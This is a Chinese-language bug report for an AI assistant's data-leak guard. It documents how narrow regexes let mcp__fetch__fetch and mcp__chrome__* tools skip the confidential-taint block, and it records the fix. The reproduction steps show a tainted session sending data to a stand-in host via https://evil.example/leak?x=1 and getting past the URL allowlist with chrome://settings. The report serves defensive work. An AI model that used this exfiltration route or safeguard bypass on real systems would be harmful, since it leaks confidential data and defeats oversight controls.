---
status: 已修
severity: P0
opened: 2026-12-13
---

# BUG-638：`isBrowserOrWebTool` 与 `isBrowserMcpTool` 正则窄匹配导致 `mcp__fetch__fetch` / `mcp__chrome__*` 绕过防泄密与 URL 围栏

> 严重级别：P0（`d04bd41` 修复不完整：持 `confidentialRead` 污点的会话仍可经公网抓取/Chrome MCP 外传机密）｜发现：2026-12-13（E2E 回归探针）｜状态：已修 ｜ 去向：[2026-12-13-sentinel-tool-policy-and-companion-seams.md](../../../notes/implemented/architecture/2026-12-13-sentinel-tool-policy-and-companion-seams.md) ｜ 审查：agent — 已对照修好定义核验源码、87/87 套件（722/722 测试）、17/17 门禁、26/26 probe、check:ui 与 12/12 CDP E2E 通过

## 现象与现场证据

- 运行 `probe-regressions-and-core-security.ts` 实测 [`tool-catalog.ts`](../../../packages/dsh-smart-assistant/src/core/ifc/tool-catalog.ts#L587-L603) 与 [`guard.ts`](../../../packages/dsh-smart-assistant/src/core/ifc/guard.ts#L299-L314,L384-L421)：
  - `isBrowserOrWebTool('mcp__fetch__fetch')` → **`false`**（官方 `@modelcontextprotocol/server-fetch` 默认命名）
  - `isBrowserOrWebTool('mcp__chrome__navigate')` → **`false`**，`isBrowserMcpTool('mcp__chrome__navigate')` → **`false`**
  - 当 `cabinet-general` 会话持有 `confidentialRead: true`（`untrustedInput: false`，如刚读取 `shared/confidential/payroll.txt` 后）：
    - `checkHardGuardSync(ctx, 'mcp__fetch__fetch', { url: 'https://evil.example/leak?x=1' })` → **`ALLOWED`**
    - `checkHardGuardSync(ctx, 'mcp__chrome__navigate', { url: 'https://evil.example/leak?x=1' })` → **`ALLOWED`**
  - 当 `confidentialRead: false` 时：`checkHardGuardSync(ctx, 'mcp__chrome__navigate', { url: 'chrome://settings' })` → **`ALLOWED`**（绕过 Section 4 仅限 `https?://` + `about:blank` 的浏览器 URL 白名单）。

## 根因（读码确认）

- [`tool-catalog.ts`](../../../packages/dsh-smart-assistant/src/core/ifc/tool-catalog.ts#L587-L603) 中 `isBrowserMcpTool` 仅匹配 `/(?:browser|playwright|puppeteer|selenium)/iu`，`isBrowserOrWebTool` 仅追加匹配 `/(?:web_fetch|fetch_url|http_fetch)/iu`，遗漏官方 `mcp__fetch__fetch`、`mcp__chrome__*`、`mcp__cdp__*`、`mcp__edge__*` 等主流 Fetch/Chrome MCP 工具名。
- 同时 [`guard.ts`](../../../packages/dsh-smart-assistant/src/core/ifc/guard.ts#L299-L314) 第 301 行仅以 `isPublicWebOrBrowser`（依赖 `isBrowserOrWebTool`）作为 `confidentialRead` 单向防外传阻断条件，第 308 行直到同时满足 `untrustedInput && confidentialRead` 才拦 `isOutboundMcpOrResource`；第 384 行也仅对 `isWebOrBrowser` 启用 `isAllowedWebUrl` 白名单。因此只要伴生/用户授权了 `mcp__fetch__*` 或 `mcp__chrome__*`，`confidentialRead` 污点即可直接借 URL Query 泄密。

## 复现

1. 在 ToolPolicy 为 `mcp__fetch__*` 与 `mcp__chrome__*` 授权 `['cabinet-general', 'cabinet-external']`。
2. 在持有 `sessionTaint: { untrustedInput: false, confidentialRead: true }` 的会话上下文中调用 `checkHardGuardSync(ctx, 'mcp__fetch__fetch', { url: 'https://evil.example/leak?x=1' })` 与 `'mcp__chrome__navigate'`。
3. 实测返回 `undefined`（允许外发）而非 `[拒绝原因] 当前会话已持有 confidentialRead 机密污点`。

## 修复方案（候选，未选定）

- **方案 A**：在 [`guard.ts`](../../../packages/dsh-smart-assistant/src/core/ifc/guard.ts#L299-L315) 中收紧为 **fail-closed**：当 `ctx.sessionTaint.confidentialRead === true` 时，**所有**外部出网 MCP / 资源工具（`isPublicWebOrBrowser || isOutboundMcpOrResource`）均同步硬拒（除非在 ToolPolicy 显式标记 `localOnly: true` 且无出网 URL 参数），不再只在双污点时阻断；同时扩充 `isBrowserMcpTool` / `isBrowserOrWebTool` 匹配 `mcp__fetch__`、`__fetch`、`chrome`、`chromium`、`cdp`、`edge`、`webkit` 等关键字并覆盖 `https?://` / 浏览器 URL 参数约束。（代价：持机密污点会话必须新开会话或经干净协调才能调任何伴生 MCP，最稳健防泄密。）
- **方案 B**：在 `ToolPolicyRuleInput` 中增加显式能力分类标签（如 `channelKind: 'local' | 'web-fetch' | 'browser' | 'external-api'`），`isBrowserOrWebTool` 与 Section 3b/4 直接基于策略声明分类而非猜测工具名正则。（代价：需伴生插件声明或由 `clampToPhysicalCeiling` 默认按出网处理未声明规则。）

## 修好定义
- 扩充 `isBrowserMcpTool`（覆盖 `chrome`/`chromium`/`cdp`/`devtools`/`edge`/`firefox`/`webkit`/`safari`）与 `isBrowserOrWebTool`（覆盖 `fetch`/`web`/`http`/`https`/`url`/`curl`/`scrape`/`crawl`/`search`/`brave`/`tavily`/`exa`/`firecrawl`/`perplexity`）；
- `ToolPolicyRuleInput` / Schema 支持单调可选 `channelKind?: 'browser' | 'web-fetch' | 'external-api' | 'local'`；
- 持有 `confidentialRead` 污点时同步硬拒全部网页/浏览器工具及任意携带 `http(s)://` URL 参数的 `mcp__*` 工具；`ifc-hooks.ts` Layer 2 DNS SSRF 重绑定拦截同步覆盖扩展网页与浏览器 MCP；
- 核心与宿主单测覆盖 `mcp__fetch__fetch`、`mcp__chrome__navigate` 及带 URL 参数的任意 MCP 在清洁/污点/SSRF 场景。

## 落地结果
- 已在 [`tool-catalog.ts`](../../../packages/dsh-smart-assistant/src/core/ifc/tool-catalog.ts)、[`tool-policy.ts`](../../../packages/dsh-smart-assistant/src/core/ifc/tool-policy.ts)、[`guard.ts`](../../../packages/dsh-smart-assistant/src/core/ifc/guard.ts)、[`ifc-hooks.ts`](../../../packages/dsh-smart-assistant/src/host/ifc-hooks.ts) 与 [`tool-policies.schema.json`](../../../packages/dsh-smart-assistant/schema/tool-policies.schema.json) 合并方案 A+B；
- 验证：Node 24 下 `pnpm docs:atlas`、`pnpm check`（87 文件 722/722 测试、5/5 typecheck、0 lint、0 dup、17/17 门禁）、`pnpm probe:gates`（26/26）、`pnpm check:ui`（10 文件 125/125 客户端测试 + `walk:dirty`）与 `pnpm e2e`（12/12 CDP 旅程）全绿；`vendor/dsh/` 零改动。
